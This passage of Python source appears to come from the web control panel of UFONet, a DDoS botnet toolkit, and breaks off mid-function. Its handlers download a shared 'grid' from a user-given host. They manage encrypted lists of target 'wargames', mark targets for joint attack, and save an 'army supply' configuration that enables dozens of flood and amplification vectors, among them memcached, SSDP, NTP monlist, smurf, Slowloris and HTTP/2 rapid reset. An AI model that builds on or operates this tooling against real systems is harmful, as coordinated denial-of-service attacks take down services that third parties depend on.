            blackhole_ip = pGet["grid_source"]
            blackhole_ip = urllib.parse.unquote(blackhole_ip)
            try:
                grid = urllib.request.urlopen('http://'+blackhole_ip+'/ufonet/grid.txt').read().decode('utf-8')
                f = open(self.grid_file, "w") # write updates to grid.txt
                f.write(grid)
                f.close()
                self.grid_text = grid
            except (OSError, socket.error, ssl.SSLError, urllib.error.URLError, http.client.HTTPException, UnicodeDecodeError, ValueError):
                grid = "[Error] [AI] Something wrong downloading. Try it again or using another source...\n"
            end_mark = "\n[Info] [AI] End of transmission. -> [Refreshing!]"
            f = open("/tmp/out", "w")
            f.write(str(grid))
            f.write(end_mark)
            f.close()
        if page == "/cmd_sync_grid_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                stream = f.read()
                stream = re.sub("(.{100})", "\\1\n", stream, 0, re.DOTALL) # regex magics! (set visual stream to 100 chars after \n)
                self.pages["/cmd_sync_grid_update"] = "<pre>"+stream+"<pre>"
        if page == "/cmd_job_remove":
            self.pages["/cmd_job_remove"] = "<pre>Removing wargame from your list...</pre>"
            try:
                job_id = pGet["id"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                job_id = ""
            if job_id != "":
                self.list_wargames.reverse() 
                try:
                    job_task = self.list_wargames[(int(job_id)-1)]
                    f = open(self.wargames_file,"r")
                    ls = f.readlines()
                    f.close()
                    f = open(self.wargames_file,"w")
                    for l in ls:
                        if str(l) != str(job_task):
                            f.write(l)
                    f.close()
                except (OSError, ValueError, IndexError, KeyError, AttributeError, TypeError):
                    pass
        if page == "/cmd_job_remove_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_job_remove_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_job_remove_all":
            self.pages["/cmd_job_remove_all"] = "<pre>Purging ALL -CLOSED- wargames from your list...</pre>"
            try:
                key_params = pGet["key"]
                sep = ","
                key = key_params.rsplit(sep, 1)[0]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                key = ""
            if key != "":
                try:
                    self.list_wargames.reverse()
                    now = strftime("%d-%m-%Y %H:%M:%S", gmtime())
                    now = strptime(now, "%d-%m-%Y %H:%M:%S")
                    f = open(self.wargames_file,"r")
                    ls = f.readlines()
                    f.close()
                    f = open(self.wargames_file,"w")
                    sep = wargames_msg_sep
                    for l in ls:
                        job_estimated = l.rsplit(sep, 1)[1]
                        self.decrypt(key, job_estimated)
                        if self.decryptedtext:
                            job_estimated = self.decryptedtext
                        else:
                            job_estimated = now
                        self.decryptedtext = ""
                        job_estimated = strptime(job_estimated, "%d-%m-%Y %H:%M:%S")
                        if (now >= job_estimated) == False: # -ONGOING-
                            f.write(l)
                    f.close()
                except (OSError, ValueError, IndexError, KeyError, AttributeError, TypeError):
                    pass
        if page == "/cmd_job_remove_all_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_job_remove_all_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_edit_supply":
            self.pages["/cmd_edit_supply"] = "<pre>Changing 'Global Army Supply' configuration...</pre>"
            try:
                supply_botnet = pGet["botnet"]
                supply_loic = pGet["loic"]
                supply_loris = pGet["loris"]
                supply_memcached = pGet.get("memcached", "0")
                supply_chargen = pGet.get("chargen", "0")
                supply_cldap = pGet.get("cldap", "0")
                supply_ssdp = pGet.get("ssdp", "0")
                supply_qotd = pGet.get("qotd", "0")
                supply_tftp = pGet.get("tftp", "0")
                supply_wsdisco = pGet.get("wsdisco", "0")
                supply_coap = pGet.get("coap", "0")
                supply_mssql = pGet.get("mssql", "0")
                supply_arms = pGet.get("arms", "0")
                supply_plex = pGet.get("plex", "0")
                supply_netbios = pGet.get("netbios", "0")
                supply_ripv1 = pGet.get("ripv1", "0")
                supply_middlebox = pGet.get("middlebox", "0")
                supply_rapidreset = pGet.get("rapidreset", "0")
                supply_slowread = pGet.get("slowread", "0")
                supply_goldeneye = pGet.get("goldeneye", "0")
                supply_finflood = pGet.get("finflood", "0")
                supply_ufosyn = pGet["ufosyn"]
                supply_spray = pGet["spray"]
                supply_smurf = pGet["smurf"]
                supply_xmas = pGet["xmas"]
                supply_nuke = pGet["nuke"]
                supply_tachyon = pGet["tachyon"]
                supply_monlist = pGet["monlist"]
                supply_fraggle = pGet["fraggle"]
                supply_sniper = pGet["sniper"]
                supply_ufoack = pGet["ufoack"]
                supply_uforst = pGet["uforst"]
                supply_droper = pGet["droper"]
                supply_overlap = pGet["overlap"]
                supply_pinger = pGet["pinger"]
                supply_ufoudp = pGet["ufoudp"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError): # default global supply army
                supply_botnet = 1
                supply_loic = 0
                supply_loris = 0
                supply_memcached = 0
                supply_chargen = 0
                supply_cldap = 0
                supply_ssdp = 0
                supply_qotd = 0
                supply_tftp = 0
                supply_wsdisco = 0
                supply_coap = 0
                supply_mssql = 0
                supply_arms = 0
                supply_plex = 0
                supply_netbios = 0
                supply_ripv1 = 0
                supply_middlebox = 0
                supply_rapidreset = 0
                supply_slowread = 0
                supply_goldeneye = 0
                supply_finflood = 0
                supply_ufosyn = 0
                supply_spray = 0
                supply_smurf = 0
                supply_xmas = 0
                supply_nuke = 0
                supply_tachyon = 0
                supply_monlist = 0
                supply_fraggle = 0
                supply_sniper = 0
                supply_ufoack = 0
                supply_uforst = 0
                supply_droper = 0
                supply_overlap = 0
                supply_pinger = 0
                supply_ufoudp = 0
            with open(self.mothership_supplycfg_file, "w") as f:
                json.dump({"botnet": supply_botnet, "loic": supply_loic, "loris": supply_loris, "ufosyn": supply_ufosyn, "spray": supply_spray, "smurf": supply_smurf, "xmas": supply_xmas, "nuke": supply_nuke, "tachyon": supply_tachyon, "monlist": supply_monlist, "fraggle": supply_fraggle, "sniper": supply_sniper, "ufoack": supply_ufoack, "uforst": supply_uforst, "droper": supply_droper, "overlap": supply_overlap, "pinger": supply_pinger, "ufoudp": supply_ufoudp, "memcached": supply_memcached, "chargen": supply_chargen, "cldap": supply_cldap, "ssdp": supply_ssdp, "qotd": supply_qotd, "tftp": supply_tftp, "wsdisco": supply_wsdisco, "coap": supply_coap, "mssql": supply_mssql, "arms": supply_arms, "plex": supply_plex, "netbios": supply_netbios, "ripv1": supply_ripv1, "middlebox": supply_middlebox, "rapidreset": supply_rapidreset, "slowread": supply_slowread, "goldeneye": supply_goldeneye, "finflood": supply_finflood}, f, indent=4)
        if page == "/cmd_job_add":
            self.pages["/cmd_job_add"] = "<pre>Adding wargame to your list...</pre>"
            try:
                job_params = pGet["id"]
                sep = ","
                job_id = job_params.rsplit(sep, 1)[0]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                job_id = ""
            if job_id != "":
                self.list_wargames.reverse() 
                try:
                    job_task = self.list_wargames[(int(job_id)-1)]
                    f = open(self.wargames_file,"r")
                    ls = f.readlines()
                    f.close()
                    f = open(self.wargames_file,"w")
                    sep = wargames_msg_sep
                    for l in ls:
                        if str(l) != str(job_task):
                            f.write(l)
                        else:
                            job_t2 = job_task.rsplit(sep, 1)[0]
                            job_creation = job_t2.rsplit(sep, 1)[0]
                            job_target = job_t2.rsplit(sep, 1)[1]
                            job_estimated = job_task.rsplit(sep, 1)[1]
                            l = str(job_creation) + wargames_msg_sep + str(job_target) + "!!!#-#" + str(job_estimated) # '!!!' target marked as job
                            f.write(l)
                    f.close()
                except (OSError, ValueError, IndexError, KeyError, AttributeError, TypeError):
                    pass
        if page == "/cmd_job_add_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_job_add_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_job_add_all":
            self.pages["/cmd_job_add_all"] = "<pre>Engaging ALL -ONGOING- wargames... ;-)</pre>"
            try:
                self.list_wargames.reverse()
                f = open(self.wargames_file,"r")
                ls = f.readlines()
                f.close()
                f = open(self.wargames_file,"w")
                sep = wargames_msg_sep
                for l in ls:
                    job_t2 = l.rsplit(sep, 1)[0]
                    job_creation = job_t2.rsplit(sep, 1)[0]
                    job_target = job_t2.rsplit(sep, 1)[1]
                    job_estimated = l.rsplit(sep, 1)[1]
                    if not "!!!" in job_target:
                        l = str(job_creation) + wargames_msg_sep + str(job_target) + "!!!#-#" + str(job_estimated)
                    else:
                        l = str(job_creation) + wargames_msg_sep + str(job_target) + wargames_msg_sep + str(job_estimated)
                    f.write(l)
                f.close()
            except (OSError, ValueError, IndexError, KeyError, AttributeError, TypeError):
                pass
        if page == "/cmd_job_add_all_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_job_add_all_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_job_cancel":
            self.pages["/cmd_job_cancel"] = "<pre>Canceling wargame from your list...</pre>"
            try:
                job_params = pGet["id"]
                sep = ","
                job_id = job_params.rsplit(sep, 1)[0]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                job_id = ""
            if job_id != "":
                self.list_wargames.reverse() 
                try:
                    job_task = self.list_wargames[(int(job_id)-1)]
                    f = open(self.wargames_file,"r")
                    ls = f.readlines()
                    f.close()
                    f = open(self.wargames_file,"w")
                    for l in ls:
                        if str(l) != str(job_task):
                            f.write(l)
                        else:
                            sep = wargames_msg_sep
                            job_t2 = job_task.rsplit(sep, 1)[0]
                            job_creation = job_t2.rsplit(sep, 1)[0]
                            job_target = job_t2.rsplit(sep, 1)[1]
                            job_target = job_target.replace("!!!","") # undo target marked as job (unjob)
                            job_estimated = job_task.rsplit(sep, 1)[1]
                            l = str(job_creation) + wargames_msg_sep + str(job_target) + wargames_msg_sep + str(job_estimated)
                            f.write(l)
                    f.close()
                except (OSError, ValueError, IndexError, KeyError, AttributeError, TypeError):
                    pass
        if page == "/cmd_job_cancel_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_job_cancel_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_job_cancel_all":
            self.pages["/cmd_job_cancel_all"] = "<pre>Canceling ALL -JOINED- wargames from your list...</pre>"
            try:
                self.list_wargames.reverse()
                f = open(self.wargames_file,"r")
                ls = f.readlines()
                f.close()
                f = open(self.wargames_file,"w")
                sep = wargames_msg_sep
                for l in ls:
                    job_t2 = l.rsplit(sep, 1)[0]
                    job_creation = job_t2.rsplit(sep, 1)[0]
                    job_target = job_t2.rsplit(sep, 1)[1]
                    job_target = job_target.replace("!!!","") # undo target marked as job (unjob)
                    job_estimated = l.rsplit(sep, 1)[1]
                    l = str(job_creation) + wargames_msg_sep + str(job_target) + wargames_msg_sep + str(job_estimated)
                    f.write(l)
                f.close()
            except (OSError, ValueError, IndexError, KeyError, AttributeError, TypeError):
                pass
        if page == "/cmd_job_cancel_all_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_job_cancel_all_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_job_filter":
            try:
                job_filter = pGet["filter"]
                job_key = pGet["key"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                job_filter = "creation"
                job_key = str(self.crypto_key)
            self.pages["/cmd_job_filter"] = "<pre>Ordering wargames by: "+esc(job_filter)+"</pre>"
            nodec_text = "KEY?"
            try:
                wargames_items=[]
                with open(self.wargames_file) as f:
                    ls = f.read().splitlines()
                _original_wargames = list(ls)
                _wargames_out = []
                for j in ls:
                    if wargames_msg_sep in j:
                        m = j.split(wargames_msg_sep)
                        wargames_creation = m[0] # creation date
                        self.decrypt(job_key, wargames_creation)
                        if self.decryptedtext:
                            wargames_creation = self.decryptedtext
                        else:
                            wargames_creation = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        wargames_target = m[1] # target
                        self.decrypt(job_key, wargames_target)
                        if self.decryptedtext:
                            wargames_target = self.decryptedtext
                            if wargames_target.startswith("www."):
                                wargames_target = wargames_target.replace("www.","")
                        else:
                            wargames_target = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        wargames_estimated = m[2] # estimated date
                        self.decrypt(job_key, wargames_estimated)
                        if self.decryptedtext:
                            wargames_estimated = self.decryptedtext
                        else:
                            wargames_estimated = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        wargames_creation = strptime(wargames_creation, "%d-%m-%Y %H:%M:%S")
                        wargames_estimated = strptime(wargames_estimated, "%d-%m-%Y %H:%M:%S")
                        wargames_items.append([wargames_creation,wargames_target,wargames_estimated])
                if job_filter == "creation":
                    wargames_items=sorted(wargames_items,key=lambda x:x[0]) # sorted by creation
                elif job_filter == "target": 
                    wargames_items=sorted(wargames_items,key=lambda x:x[1]) # sorted by target
                elif job_filter == "estimated": 
                    wargames_items=sorted(wargames_items,key=lambda x:x[2]) # sorted by estimated
                else:
                    wargames_items=sorted(wargames_items,key=lambda x:x[0]) # sorted by creation
                for i in wargames_items:
                    wargames_creation = i[0]
                    wargames_creation = strftime("%d-%m-%Y %H:%M:%S", wargames_creation)
                    self.encrypt(job_key, wargames_creation)
                    if self.encryptedtext:
                        wargames_creation = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    wargames_target = str(i[1])
                    self.encrypt(job_key, wargames_target)
                    if self.encryptedtext:
                        wargames_target = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer
                    wargames_estimated = i[2]
                    wargames_estimated = strftime("%d-%m-%Y %H:%M:%S", wargames_estimated)
                    self.encrypt(job_key, wargames_estimated)
                    if self.encryptedtext:
                        wargames_estimated = self.encryptedtext
                    self.encryptedtext = "" # clean encryptedtext buffer  
                    l = str(wargames_creation) + wargames_msg_sep + str(wargames_target) + wargames_msg_sep + str(wargames_estimated)
                    _wargames_out.append(l)
                self._filter_rewrite(self.wargames_file, _wargames_out, _original_wargames)
            except (OSError, ValueError, IndexError, KeyError, AttributeError, TypeError):
                pass
        if page == "/cmd_job_filter_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_job_filter_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_link_filter":
            try:
                link_filter = pGet["filter"]
                link_key = pGet["key"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                link_filter = "creation"
                link_key = str(self.crypto_key)
            self.pages["/cmd_link_filter"] = "<pre>Ordering links by: "+esc(link_filter)+"</pre>"
            nodec_text = "KEY?"
            try:
                links_items=[]
                with open(self.links_file) as f:
                    ls = f.read().splitlines()
                _original_links = list(ls)
                _links_out = []
                for j in ls:
                    if links_msg_sep in j:
                        m = j.split(links_msg_sep)
                        link_creation = m[0] # creation date
                        self.decrypt(link_key, link_creation)
                        if self.decryptedtext:
                            link_creation = self.decryptedtext
                        else:
                            link_creation = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        link_url = m[1] # url
                        self.decrypt(link_key, link_url)
                        if self.decryptedtext:
                            link_url = self.decryptedtext
                            if link_url.startswith("www."):
                                link_url = link_url.replace("www.","")
                        else:
                            link_url = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        link_topic = m[2] # topic
                        self.decrypt(link_key, link_topic)
                        if self.decryptedtext:
                            link_topic = self.decryptedtext
                        else:
                            link_topic = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        link_creation = strptime(link_creation, "%d-%m-%Y %H:%M:%S")
                        links_items.append([link_creation,link_url,link_topic])
                if link_filter == "creation":
                    links_items=sorted(links_items,key=lambda x:x[0]) # sorted by creation
                elif link_filter == "url": 
                    links_items=sorted(links_items,key=lambda x:x[1]) # sorted by url
                elif link_filter == "topic": 
                    links_items=sorted(links_items,key=lambda x:x[2]) # sorted by topic
                else:
                    links_items=sorted(links_items,key=lambda x:x[0]) # sorted by creation
                for i in links_items:
                    link_creation = i[0]
                    link_creation = strftime("%d-%m-%Y %H:%M:%S", link_creation)
                    self.encrypt(link_key, link_creation)
                    if self.encryptedtext:
                        link_creation = self.encryptedtext
                    else:
                        link_creation = nodec_text
                    self.encryptedtext = "" # clean encryptedtext buffer
                    link_url = str(i[1])
                    self.encrypt(link_key, link_url)
                    if self.encryptedtext:
                        link_url = self.encryptedtext
                    else:
                        link_url = nodec_text
                    self.encryptedtext = "" # clean encryptedtext buffer
                    link_topic = str(i[2])
                    self.encrypt(link_key, link_topic)
                    if self.encryptedtext:
                        link_topic = self.encryptedtext
                    else:
                        link_topic = nodec_text
                    self.encryptedtext = "" # clean encryptedtext buffer 
                    l = str(link_creation) + links_msg_sep + str(link_url) + links_msg_sep + str(link_topic)
                    _links_out.append(l)
                self._filter_rewrite(self.links_file, _links_out, _original_links)
            except (OSError, ValueError, IndexError, KeyError, AttributeError, TypeError):
                pass
        if page == "/cmd_link_filter_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_link_filter_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_stream_filter":
            try:
                stream_filter = pGet["filter"]
                stream_key = pGet["key"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                stream_filter = "creation"
                stream_key = str(self.crypto_key)
            self.pages["/cmd_stream_filter"] = "<pre>Ordering streams by: "+esc(stream_filter)+"</pre>"
            nodec_text = "KEY?"
            try:
                streams_items=[]
                with open(self.streams_file) as f:
                    ls = f.read().splitlines()
                _original_streams = list(ls)
                _streams_out = []
                for j in ls:
                    if streams_msg_sep in j:
                        m = j.split(streams_msg_sep)
                        stream_creation = m[0] # creation date
                        self.decrypt(stream_key, stream_creation)
                        if self.decryptedtext:
                            stream_creation = self.decryptedtext
                        else:
                            stream_creation = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        stream_url = m[1] # url
                        self.decrypt(stream_key, stream_url)
                        if self.decryptedtext:
                            stream_url = self.decryptedtext
                            if stream_url.startswith("www."):
                                stream_url = stream_url.replace("www.","")
                        else:
                            stream_url = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        stream_topic = m[2] # topic
                        self.decrypt(stream_key, stream_topic)
                        if self.decryptedtext:
                            stream_topic = self.decryptedtext
                        else:
                            stream_topic = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        stream_creation = strptime(stream_creation, "%d-%m-%Y %H:%M:%S")
                        streams_items.append([stream_creation,stream_url,stream_topic])
                if stream_filter == "creation":
                    streams_items=sorted(streams_items,key=lambda x:x[0]) # sorted by creation
                elif stream_filter == "url": 
                    streams_items=sorted(streams_items,key=lambda x:x[1]) # sorted by url
                elif stream_filter == "topic": 
                    streams_items=sorted(streams_items,key=lambda x:x[2]) # sorted by topic
                else:
                    streams_items=sorted(streams_items,key=lambda x:x[0]) # sorted by creation
                for i in streams_items:
                    stream_creation = i[0]
                    stream_creation = strftime("%d-%m-%Y %H:%M:%S", stream_creation)
                    self.encrypt(stream_key, stream_creation)
                    if self.encryptedtext:
                        stream_creation = self.encryptedtext
                    else:
                        stream_creation = nodec_text
                    self.encryptedtext = "" # clean encryptedtext buffer
                    stream_url = str(i[1])
                    self.encrypt(stream_key, stream_url)
                    if self.encryptedtext:
                        stream_url = self.encryptedtext
                    else:
                        stream_url = nodec_text
                    self.encryptedtext = "" # clean encryptedtext buffer
                    stream_topic = str(i[2])
                    self.encrypt(stream_key, stream_topic)
                    if self.encryptedtext:
                        stream_topic = self.encryptedtext
                    else:
                        stream_topic = nodec_text
                    self.encryptedtext = "" # clean encryptedtext buffer 
                    l = str(stream_creation) + streams_msg_sep + str(stream_url) + streams_msg_sep + str(stream_topic)
                    _streams_out.append(l)
                self._filter_rewrite(self.streams_file, _streams_out, _original_streams)
            except (OSError, ValueError, IndexError, KeyError, AttributeError, TypeError):
                pass
        if page == "/cmd_stream_filter_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_stream_filter_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_globalnet_filter":
            try:
                globalnet_filter = pGet["filter"]
                globalnet_key = pGet["key"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                globalnet_filter = "owner"
                globalnet_key = str(self.crypto_key)
            self.pages["/cmd_globalnet_filter"] = "<pre>Ordering Global.Net by: "+esc(globalnet_filter)+"</pre>"
            nodec_text = "KEY?"
            try:
                globalnet_items=[]
                with open(self.globalnet_file) as f:
                    ls = f.read().splitlines()
                _original_globalnet = list(ls)
                _globalnet_out = []
                for j in ls:
                    if globalnet_msg_sep in j:
                        m = j.split(globalnet_msg_sep)
                        globalnet_owner = m[0] # owner
                        self.decrypt(globalnet_key, globalnet_owner)
                        if self.decryptedtext:
                            globalnet_owner = self.decryptedtext
                        else:
                            globalnet_owner = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        globalnet_comment = m[1] # comment
                        self.decrypt(globalnet_key, globalnet_comment)
                        if self.decryptedtext:
                            globalnet_comment = self.decryptedtext
                        else:
                            globalnet_comment = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        globalnet_warp = m[2] # warp
                        self.decrypt(globalnet_key, globalnet_warp)
                        if self.decryptedtext:
                            globalnet_warp = self.decryptedtext
                        else:
                            globalnet_warp = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        globalnet_ip = m[3] # ip
                        self.decrypt(globalnet_key, globalnet_ip)
                        if self.decryptedtext:
                            globalnet_ip = self.decryptedtext
                        else:
                            globalnet_ip = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        globalnet_items.append([globalnet_owner,globalnet_comment,globalnet_warp,globalnet_ip])
                if globalnet_filter == "owner":
                    globalnet_items=sorted(globalnet_items,key=lambda x:x[0]) # sorted by owner
                elif globalnet_filter == "comment": 
                    globalnet_items=sorted(globalnet_items,key=lambda x:x[1]) # sorted by comment
                elif globalnet_filter == "warp": 
                    globalnet_items=sorted(globalnet_items,key=lambda x:x[2]) # sorted by warp
                elif globalnet_filter == "ip": 
                    globalnet_items=sorted(globalnet_items,key=lambda x:x[3]) # sorted by ip
                else:
                    globalnet_items=sorted(globalnet_items,key=lambda x:x[0]) # sorted by owner
                for i in globalnet_items:
                    globalnet_owner = str(i[0])
                    self.encrypt(globalnet_key, globalnet_owner)
                    if self.encryptedtext:
                        globalnet_owner = self.encryptedtext
                    else:
                        globalnet_owner = nodec_text
                    self.encryptedtext = "" # clean encryptedtext buffer
                    globalnet_comment = str(i[1])
                    self.encrypt(globalnet_key, globalnet_comment)
                    if self.encryptedtext:
                        globalnet_comment = self.encryptedtext
                    else:
                        globalnet_comment = nodec_text
                    self.encryptedtext = "" # clean encryptedtext buffer
                    globalnet_warp = str(i[2])
                    self.encrypt(globalnet_key, globalnet_warp)
                    if self.encryptedtext:
                        globalnet_warp = self.encryptedtext
                    else:
                        globalnet_warp = nodec_text
                    self.encryptedtext = "" # clean encryptedtext buffer 
                    globalnet_ip = str(i[3])
                    self.encrypt(globalnet_key, globalnet_ip)
                    if self.encryptedtext:
                        globalnet_ip = self.encryptedtext
                    else:
                        globalnet_ip = nodec_text
                    self.encryptedtext = "" # clean encryptedtext buffer 
                    l = str(globalnet_owner) + globalnet_msg_sep + str(globalnet_comment) + globalnet_msg_sep + str(globalnet_warp) + globalnet_msg_sep + str(globalnet_ip)
                    _globalnet_out.append(l)
                self._filter_rewrite(self.globalnet_file, _globalnet_out, _original_globalnet)
            except (OSError, ValueError, IndexError, KeyError, AttributeError, TypeError):
                pass
        if page == "/cmd_globalnet_filter_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_globalnet_filter_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_grid_filter":
            try:
                grid_filter = pGet["filter"]
                grid_key = pGet["key"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                grid_filter = "missions" # default grid order by
                grid_key = str(self.crypto_key)
            self.pages["/cmd_grid_filter"] = "<pre>Ordering grid by: "+esc(grid_filter)+"</pre>"
            nodec_text = "KEY?"
            nodec_num = 0
            try:
                grid_items=[]
                with open(self.grid_file) as f:
                    ls = f.read().splitlines()
                _original_grid = list(ls)
                _grid_out = []
                for j in ls:
                    if grid_msg_sep in j:
                        version = j.count(grid_msg_sep) # check UFONet stream version (10->0.9|11->1.0|12->1.1|13->1.2)
                        m = j.split(grid_msg_sep)
                        grid_nickname = m[0] # nickname
                        self.decrypt(grid_key, grid_nickname)
                        if self.decryptedtext:
                            grid_nickname = str(self.decryptedtext)
                        else:
                            grid_nickname = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        grid_ranking = m[1] # ranking
                        self.decrypt(grid_key, grid_ranking)
                        if self.decryptedtext:
                            try:
                                grid_ranking = int(self.decryptedtext)
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_ranking = nodec_num
                        else:
                            grid_ranking = nodec_num
                        self.decryptedtext = "" # clean decryptedtext buffer
                        grid_totalchargo = m[2] # total chargo
                        self.decrypt(grid_key, grid_totalchargo)
                        if self.decryptedtext:
                            try:
                                grid_totalchargo = int(self.decryptedtext)
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_totalchargo = nodec_num
                        else:
                            grid_totalchargo = nodec_num
                        self.decryptedtext = "" # clean decryptedtext buffer
                        grid_dorking = m[3] # dorking
                        self.decrypt(grid_key, grid_dorking)
                        if self.decryptedtext:
                            try:
                                grid_dorking = int(self.decryptedtext)
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_dorking = nodec_num
                        else:
                            grid_dorking = nodec_num
                        self.decryptedtext = "" # clean decryptedtext buffer
                        grid_transferred = m[4] # transferred
                        self.decrypt(grid_key, grid_transferred)
                        if self.decryptedtext:
                            try:
                                grid_transferred = int(self.decryptedtext)
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_transferred = nodec_num
                        else:
                            grid_transferred = nodec_num
                        self.decryptedtext = "" # clean decryptedtext buffer
                        grid_maxchargo = m[5] # maxchargo
                        self.decrypt(grid_key, grid_maxchargo)
                        if self.decryptedtext:
                            try:
                                grid_maxchargo = int(self.decryptedtext)
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_maxchargo = nodec_num
                        else:
                            grid_maxchargo = nodec_num
                        self.decryptedtext = "" # clean decryptedtext buffer
                        grid_missions = m[6] # missions
                        self.decrypt(grid_key, grid_missions)
                        if self.decryptedtext:
                            try:
                                grid_missions = int(self.decryptedtext)
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_missions = nodec_num
                        else:
                            grid_missions = nodec_num
                        self.decryptedtext = "" # clean decryptedtext buffer
                        grid_attacks = m[7] # attacks
                        self.decrypt(grid_key, grid_attacks)
                        if self.decryptedtext:
                            try:
                                grid_attacks = int(self.decryptedtext)
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_attacks = nodec_num
                        else:
                            grid_attacks = nodec_num
                        self.decryptedtext = "" # clean decryptedtext buffer
                        grid_loic = m[8] # loic
                        self.decrypt(grid_key, grid_loic)
                        if self.decryptedtext:
                            try:
                                grid_loic = int(self.decryptedtext)
                            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                grid_loic = nodec_num
                        else:
                            grid_loic = nodec_num
                        if version > 17 or version == 17 or version == 16 or version == 15 or version == 12 or version == 11:
                            grid_loris = m[9] # loris
                            self.decrypt(grid_key, grid_loris)
                            if self.decryptedtext:
                                try:
                                    grid_loris = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_loris = nodec_num
                            else:
                                grid_loris = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                        else:
                            grid_loris = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not loris present
                            self.decrypt(grid_key, grid_loris)
                            if self.decryptedtext:
                                try:
                                    grid_loris = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_loris = nodec_num
                            else:
                                grid_loris = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                        if version > 17 or version == 17 or version == 16 or version == 15 or version == 12:
                            grid_ufosyn = m[10] # ufosyn
                            self.decrypt(grid_key, grid_ufosyn)
                            if self.decryptedtext:
                                try:
                                    grid_ufosyn = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_ufosyn = nodec_num
                            else:
                                grid_ufosyn = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                        else:
                            grid_ufosyn = str("2OwgWPTsDw8k6f6sgnGLOw8vAb1PSrs+NkeLNPxEyJO3ahKV0Q==") # not ufosyn present
                            self.decrypt(grid_key, grid_ufosyn)
                            if self.decryptedtext:
                                try:
                                    grid_ufosyn = int(self.decryptedtext)
                                except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                                    grid_ufosyn = nodec_num
                            else:
                                grid_ufosyn = nodec_num
                            self.decryptedtext = "" # clean decryptedtext buffer
                        if version > 17 or version == 17 or version == 16 or version == 15: 
                            grid_spray = m[11] # spray
                            self.decrypt(grid_key, grid_spray)
                            if self.decryptedtext:
                                try:
